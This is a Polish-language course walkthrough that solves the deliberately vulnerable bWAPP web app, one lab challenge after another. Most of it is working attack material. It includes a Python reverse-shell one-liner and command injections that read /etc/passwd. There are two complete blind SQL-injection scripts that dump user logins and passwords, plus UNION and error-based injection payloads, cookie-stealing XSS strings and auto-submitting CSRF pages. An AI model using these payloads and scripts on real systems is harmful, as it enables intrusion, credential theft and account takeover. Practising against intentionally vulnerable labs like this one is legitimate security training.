---
course: cybersecurity
version: 0.0.1
author: Jakub Halfar
---
# A1 - Injection
## HTML Injection - Reflected (GET)
### Low
Wpisujemy dowolny znacznik HTML w dowolne z pól, np:
First name: `<h1>HACKED</h1>`
Last name: `test`

Alternatywnie wpisujemy odpowiedni URL, np:
`http://localhost/htmli_get.php?firstname=%3Ch1%3EHACKED%3C%2Fh1%3E&lastname=test&form=submit`
### Medium
Enkodujemy znaczniki HTML
- Metoda 1: https://www.urlencoder.org/
- Metoda 2: Burp -> Decoder
- Metoda 3: Ręcznie:
`<` --> `%3C`
`>` --> `%3E`
`/` --> `%2F`

First name: `%3Ch1%3EHACKED%3C%2Fh1%3E`
Last name: `test`
## HTML Injection - Reflected (POST)
### Low
Wpisujemy dowolny znacznik HTML w dowolne z pól, np:
First name: `<h1>HACKED</h1>`
Last name: `test`
### Medium
Enkodujemy znaczniki HTML
- Metoda 1: https://www.urlencoder.org/
- Metoda 2: Burp -> Decoder
- Metoda 3: Ręcznie:
`<` --> `%3C`
`>` --> `%3E`
`/` --> `%2F`
## HTML Injection - Reflected (URL)
### Low
1. Burp -> Proxy -> Open browser
2. Burp -> Proxy -> Intercept on
3. Wchodzimy na stronę z zadaniem
4. Modyfikujemy pierwszą linijkę requesta z:
`GET /htmli_current_url.php HTTP/1.1`
na:
`GET /htmli_current_url.php/<h1>HACKED</h1> HTTP/1.1`
5. Forwardujemy request
### Medium
Brak rozwiązania
## HTML Injection - Stored (Blog)
### Low
Wpisujemy dowolny znacznik HTML w pole tekstowe:
`<h1>HACKED</h1>`
## iFrame Injection
### Low
Wstrzyknięcie HTML (poprawne zamknięcie tagów):
`http://localhost/iframei.php?ParamUrl=robots.txt&ParamHeight=250&ParamWidth=250"></iframe><h2>HACKED</h2><iframe x="`

Wstrzyknięcie HTML (zakomentowanie reszty strony):
`http://localhost/iframei.php?ParamUrl=robots.txt&ParamHeight=250&ParamWidth=250"></iframe><h2>HACKED</h2><!--`

Wstrzyknięcie JS:
`http://localhost/iframei.php?ParamUrl=robots.txt&ParamHeight=250&ParamWidth=250" onload=alert(1)>`
### Medium
Te same metody, co dla Low
## OS Command Injection
### Low
`www.nsa.gov; cat /etc/passwd`
`www.nsa.gov & cat /etc/passwd`
### Medium
`www.nsa.gov | cat /etc/passwd`
## OS Command Injection - Blind
### Low
1. Pobieramy nasz adres komendą `ifconfig`. Załóżmy, że jest to `10.0.2.15`
2. Otwieramy nasłuchiwanie: `nc -lvnp 4444`
3. Payload:
```sh
|python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.2.15",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

## PHP Code Injection
### Low
Wpisujemy w URL:
`http://localhost/phpi.php?message=test;system(%27cat%20%2Fetc%2Fpasswd%27)`

## SQL Injection (GET/Search)
### Low
Wyciągamy informacje o użytkownikach
`' UNION SELECT 1,login,password,email,5,6,7 FROM users #`

Jak dojść do informacji o nazwach tabeli i kolumn krok po kroku?
1. Znajdujemy informację o tym, że dany input jest podatny:
`'` -> dostajemy błąd w składni
2. Naprawiamy zapytanie żeby nie było błędu (dodajemy znak komentarza, natomiast jako że bezpośrednio po znaku komentarza jest znak `%` w kodzie PHP, należy np. dodatkową spację lub inny poprawny znak)
`' -- -` lub `' -- ` lub `' -- a` lub `'#`
3. Znajdujemy poprawną ilość kolumn:
`' UNION SELECT 1,2,3,4,5,6,7-- -`
4. Znajdujemy informacje o tabelach
`' UNION SELECT 1,2,3,4,table_name,6,7 FROM information_schema.tables-- -`
5. Znajdujemy informację kolumnach:
`' UNION SELECT 1,2,3,column_name,table_name,6,7 FROM information_schema.columns-- -`
6. Wyciągamy informacje o użytkownikach:
`' UNION SELECT 1,login,password,email,secret,6,7 FROM users-- -`
## SQL Injection (GET/Select)
### Low
Wybierana opcja pojawia się w URL, dlatego możemy edytować zapytanie. Jako że zawsze wyświetla się tylko jedne, wybieramy taki ID filmu, dla którego nie istniej wpis po to, żeby dodatkowe zapytanie się wyświetliło
`http://localhost/sqli_2.php?movie=1000%20UNION%20SELECT%201,login,password,email,5,6,7%20FROM%20users%20#&action=go`
### Medium
Ta sama metoda
`1000 UNION SELECT 1,login,password,email,5,6,7 FROM users`
## SQL Injection (POST/Search)
### Low
Przechwytujemy zapytanie w Burpie i wpisujemy w body:
`title=' UNION SELECT 1,login,password,email,5,6,7 FROM users #&action=search`
## SQL Injection (POST/Select)
### Low
Przechwytujemy zapytanie i podmieniamy body:
`movie=1000%20UNION%20SELECT%201,login,password,email,5,6,7%20FROM%20users%20#&action=go`
### Medium
To samo, co dla low
## SQL Injection (AJAX/JSON/JQUERY)
### Low
`' UNION SELECT 1,login,password,email,5,6,7 FROM users #`
## SQL Injection (Login Form/Hero)
### Low
Login:
`' OR 1=1 #`
`' OR 1=1 -- `
`' OR 1=1 -- -`
## SQL Injection (Login Form/User)
### Low
1. Szukamy poprawnej ilości kolumn
`' UNION SELECT 1,2,3,4,5,6,7,8,9 #`
2. Wyciągamy informację o bazie
`' UNION SELECT EXTRACTVALUE(1, CONCAT(0x5c, (SELECT database()))),2,3,4,5,6,7,8,9 #`
3. Wyciągamy informacje o tabelach
`' UNION SELECT EXTRACTVALUE(1, CONCAT(0x5c, (SELECT table_name FROM information_schema.tables WHERE table_schema="bWAPP" LIMIT 1 OFFSET 0))),2,3,4,5,6,7,8,9 #`
4. Wyciągamy informację o kolumnach
`' UNION SELECT EXTRACTVALUE(1, CONCAT(0x5c, (SELECT column_name FROM information_schema.columns WHERE table_name="users" LIMIT 1 OFFSET 0))),2,3,4,5,6,7,8,9 #`
5. Wyciągamy login i hasło
`' UNION SELECT EXTRACTVALUE(1, CONCAT(0x5c, (SELECT CONCAT(login,"//",password) FROM users LIMIT 1))),2,3,4,5,6,7,8,9 #`
6. Error jest ucięty, więc przesuwamy odpowiedź, aby uzyskać drugą część:
`' UNION SELECT EXTRACTVALUE(1, CONCAT(0x5c, (SELECT SUBSTRING(CONCAT(login,"//",password),32) FROM users LIMIT 1))),2,3,4,5,6,7,8,9 #`
## SQL Injection - Stored (Blog)
### Low
`1', (select group_concat(table_name) from information_schema.tables where table_schema=database() )) -- -`

`1', (select group_concat(concat(login,"\\",password)) from users )) -- -`
## SQL Injection - Stored (User-Agent)
Przechwytujemy zapytanie w Burp i podmieniamy:
`User-Agent: 1', (select group_concat(concat(login,"\\",password)) from users )) -- -`
## SQL Injection - Blind - Boolean-Based
### Low
`'XOR(IF(1=1,sleep(1),0))XOR'`
`'XOR(IF((SELECT SUBSTRING(login,1,1) FROM users WHERE id=1)='a' ,sleep(1),0))XOR'`

Binary search:
`'XOR(IF((SELECT ASCII(SUBSTRING(database(),1,1))) >=79,sleep(1),1))XOR'`

```python
import requests  
import sys  

headers={"Cookie":"PHPSESSID=vcqare3u6ma5eo7trujj5reti0; security_level=0"}

def binarySearch(URL, index,limit):  
    low = 32  
    high = 126  
    while low <= high:  
        mid = (high + low) // 2  
        if mid == low :  
            return chr(mid)  
        url = URL + f"?title='XOR(if((select ascii(substring(table_name,{index},1)) from information_schema.tables where table_schema='bWAPP' LIMIT {limit},1)<{mid},1,0))XOR'"  
        response = requests.get(url=url,headers=headers)  
        if "does not exist" in response.text:  
            low = mid  
        else:  
            high = mid  
  
  
def extractData(URL,length,row):  
    data = ""  
    for index in range(1,length+1):  
        data += binarySearch(URL,index,row)  
    print(data)  
    data = ""  
  
  
def findlength(URL,row):  
    low = 1  
    high = 200  
    while low <= high:  
        mid = (high + low) // 2  
        if mid == low :  
            length = mid  
            print("Length: {}".format(length))  
            extractData(URL,length,row)  
            return mid  
        url = URL + f"?title='XOR(if((select length(table_name) from information_schema.tables where table_schema='bWAPP' LIMIT {row},1)<{mid},1,0))XOR'"  
        response = requests.get(url=url,headers=headers)  
        if "does not exist" in response.text:  
            low = mid  
        else:  
            high = mid  
  
  
def findrowcount(URL):  
    i = 1  
    while i < 20:  
        url = URL + f"?title='XOR(if((select count(table_name) from information_schema.tables where table_schema='bWAPP') = {i},1,0))XOR'"  
        response = requests.get(url=url,headers=headers)  
        if not("does not exist" in response.text):  
            return i  
        i += 1  
  
def detectSQLi(URL):  
    url = URL + "?title=' or 1=1 -- -"  
    response = requests.get(url=url,headers=headers)  
    return ("does not exist" in response.text)  
  
def main():  
    URL = "http://127.0.0.1/sqli_4.php"  
    if detectSQLi(URL):  
        print("SQLi not detected")  
    else:  
        print("SQLi detected trying to exploit...")  
        count = findrowcount(URL)  
        print("Row count: {}".format(count))  
        for row in range (0,count):  
            length = findlength(URL,row)  
  
  
if __name__ == "__main__":  
    try:  
        main()  
    except KeyboardInterrupt:  
        sys.exit(1)
```
## SQL Injection - Blind - Time based
### Low
```python
import requests  
import time  
import sys  

headers={"Cookie":"PHPSESSID=vcqare3u6ma5eo7trujj5reti0; security_level=0"}

def binarySearch(URL, index):  
    low = 32  
    high = 126  
    while low <= high:  
        mid = (high + low) // 2  
        if mid == low :  
            return chr(mid)  
        url = URL + f"?title='XOR(if((select ascii(substring(concat(login,'-',password),{index},1)) from users LIMIT 1)<{mid},sleep(1),1))XOR'"  
        start_time = time.time()  
        requests.get(url=url,headers=headers)  
        finish_time = time.time()  
        request_time = finish_time - start_time  
        if request_time >= 2:  
            high = mid  
        else:  
            low = mid  
  
  
def extractData(URL,length):  
    data = ""  
    for index in range(1,length+1):  
        data += binarySearch(URL,index)  
        print(data)  
    print(data)  
  
  
def findlength(URl):  
    low = 1  
    high = 200  
    while low <= high:  
        mid = (high + low) // 2  
        if mid == low :  
            return mid  
        url = URl + f"?title='XOR(if((select length(concat(login,'-',password)) from users LIMIT 1)<{mid},sleep(1),1))XOR'"  
        start_time = time.time()  
        requests.get(url=url,headers=headers)  
        finish_time = time.time()  
        request_time = finish_time - start_time  
        if request_time >= 2:  
            high = mid  
        else:  
            low = mid  
  
  
def detectSQLi(URL):  
    url = URL + "?title='XOR(if(sysdate()=now(),sleep(2),1))XOR'"  
    start_time = time.time()  
    response = requests.get(url=url,headers=headers)  
    finish_time = time.time()  
    request_time = finish_time - start_time  
    if request_time >= 2:  
        return True  
    else:  
        return False  
  
  
def main():  
    URL = "http://127.0.0.1/sqli_15.php"  
    if detectSQLi(URL):  
        print("SQLi detected trying to exploit...")  
        length = findlength(URL)  
        print("Length: {}".format(length))  
        extractData(URL,length)  
    else:  
        print("SQLi not detected.")  
  
  
if __name__ == "__main__":  
    try:  
        main()  
    except KeyboardInterrupt:  
        sys.exit(1)
```
## XML/XPath Injection (Login Form)
### Low
Password: `' or '1'='1`
# A2 - Broken Auth. & Session Mgmt.
## Broken Auth. - Forgotten Function
## Low
Wpisanie maila użytkownika podaje jego wartość sekretu
## Broken Auth. - Insecure Login Forms
## Low
Białym tekstem za "Login:" oraz "Password:" są podane dane do logowania (widoczne też w kodzie strony)
Login: `tonystark`
Password: `I am Iron Man`
### Medium
W kodzie strony jest funkcja obliczająca wartość `secret`. Po uruchomieniu tego kodu lokalnie dostajemy hasło: `hulk smash!`
### Hard
Login: `bee`
Password: `bug`
## Broken Auth. - Logout Management
### Low
Po wylogowaniu można wrócić na poprzednią stronę, omijając wylogowanie
## Session Mgmt. - Administrative Portals
### Low
Podmieniamy w URL:
`http://localhost/smgmt_admin_portal.php?admin=1`
## Medium
Podmieniamy cookies w Burpie:
`Cookie: PHPSESSID=j2nnhqah81uv307ens4smfmc15; security_level=1; admin=1`
## Session Mgmt. - Cookies (HTTPOnly)
## Low
Podmieniamy cookies w Burp

Ciasteczka bez flagi `HttpOnly` są widoczne zarówno w JS, jak w i tabeli
## Session Mgmt. - Cookies (Secure)
### Low
Ciasteczka bez `Secure` są przesyłane także w `http` (bez `s`)
## Session Mgmt. - Session ID in URL
### Low
ID sesji jest w URL - można je wykraść
# A3 - Cross-Site Scripting (XSS)
## XSS - Reflected (GET)
### Low
`<script>alert(document.cookie)</script>`
### Medium
`<script>alert(document.cookie)</script>`
## XSS - Reflected (POST)
### Low
`<script>alert(document.cookie)</script>`
### Medium
`<script>alert(document.cookie)</script>`

## XSS - Reflected (JSON)
### Low
`"}]}'; alert(document.cookie)</script>`
## XSS - Reflected (AJAX/JSON)
### Low
`<img src=x onerror=alert(document.cookie)>`
### Medium
`<img src=x onerror=alert(document.cookie)>`
## XSS - Reflected (AJAX/XML)
### Low
HTML Encode:
`&lt;img src=x onerror=alert(document.cookie)&gt;`
### Medium
`&lt;img src=x onerror=alert(document.cookie)&gt;`
## XSS - Reflected (Back Button)
Z menu głównego wybieramy to zadanie i przechwytujemy zapytanie. Następnie podmieniamy:
`Referer: ';alert(document.cookie);'`
Od teraz kliknięcie przycisku "Go back" powoduje XSS
## XSS - Reflected (Custom Header)
### Low
Dodajemy header w Burp:
`bWAPP: <script>alert(document.cookie)</script>`
### Medium
`bWAPP: <script>alert(document.cookie)</script>`
## XSS - Reflected (Eval)
### Low
Podmieniamy URL:
`http://localhost/xss_eval.php?date=alert(document.cookie)`
### Medium
To samo
### High
To samo
## XSS - Reflected (HREF)
### Low
`><script>alert(document.cookie)</script><`
## XSS - Reflected (Login Form)
### Low
`';<script>alert(document.cookie)</script>`
## XSS - Reflected (PHP_SELF)
### Low
`<script>alert(document.cookie)</script>`
### Medium
`<script>alert(document.cookie)</script>`
## XSS - Reflected (Referer)
### Low
Ustawiamy nagłówek w Burp:
`Referer: <script>alert(document.cookie)</script>`
### Medium
`Referer: <script>alert(document.cookie)</script>`
## XSS - Reflected (User-Agent)
### Low
Ustawiamy nagłówek w Burp:
`User-Agent: <script>alert(document.cookie)</script>`
### Medium
`User-Agent: <script>alert(document.cookie)</script>`
## XSS - Stored (Blog)
### Low
`<script>alert(document.cookie)</script>`
### Medium
`<script>alert(document.cookie)</script>`
## XSS - Stored (Change Secret)
### Low
Zmienamy body zapytania w Burp:
`secret=secret&login="><script>alert(document.cookie)</script>&action=change`
## XSS - Stored (User-Agent)
### Low
Wykonujemy zapytanie z headerem:
`User-Agent: <script>alert(document.cookie)</script>`
### Medium
`User-Agent: <script>alert(document.cookie)</script>`
# A4 - Insecure Direct Object References
## Insecure DOR (Change Secret)
### Low
Podmieniamy body w Burp:
`secret=test&login=other_user&action=change`
## Insecure DOR (Reset Secret)
### Low
Podmieniamy body w Burp:
`<reset><login>other_user</login><secret>Other secret</secret></reset>`
## Insecrue DOR (Order Tickets)
Podmieniamy body w Burp:
`ticket_quantity=10&ticket_price=0&action=order`
# A8 - Cross-Site Request Forgery (CSRF)
## CSRF (Change Password)
### Low
```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
    <form action="http://localhost:80/csrf_1.php" method="GET">
        <input type="hidden" name="password_new" value="bug"></p>
        <input type="hidden" name="password_conf" value="bug"></p>  
        <button type="submit" name="action" value="change" style="display: none;"></button>   
    </form>
    <script>
        document.querySelector("button[type=submit]").click();
    </script>
</body>
</html>
```
## CSRF (Change Secret)
### Low
```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
    <form action="http://localhost:80/csrf_3.php" method="GET">
        <input type="text" name="secret" value="new_secret"></p>
        <input type="hidden" name="login" value="bee">
        <button type="submit" name="action" value="change" style="display: none;"></button>   
    </form>
    <script>
        document.querySelector("button[type=submit]").click();
    </script>
</body>
</html>
```
## CSRF (Transfer Amount)
### Low
```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
</head>
<body>
    <form action="http://localhost:80/csrf_2.php" method="GET">
        <input type="text" name="account" value="123-45678-90">
        <input type="text" name="amount" value="100">
        <button type="submit" name="action" value="change" style="display: none;"></button>   
    </form>
    <script>
        document.querySelector("button[type=submit]").click();
    </script>
</body>
</html>
```
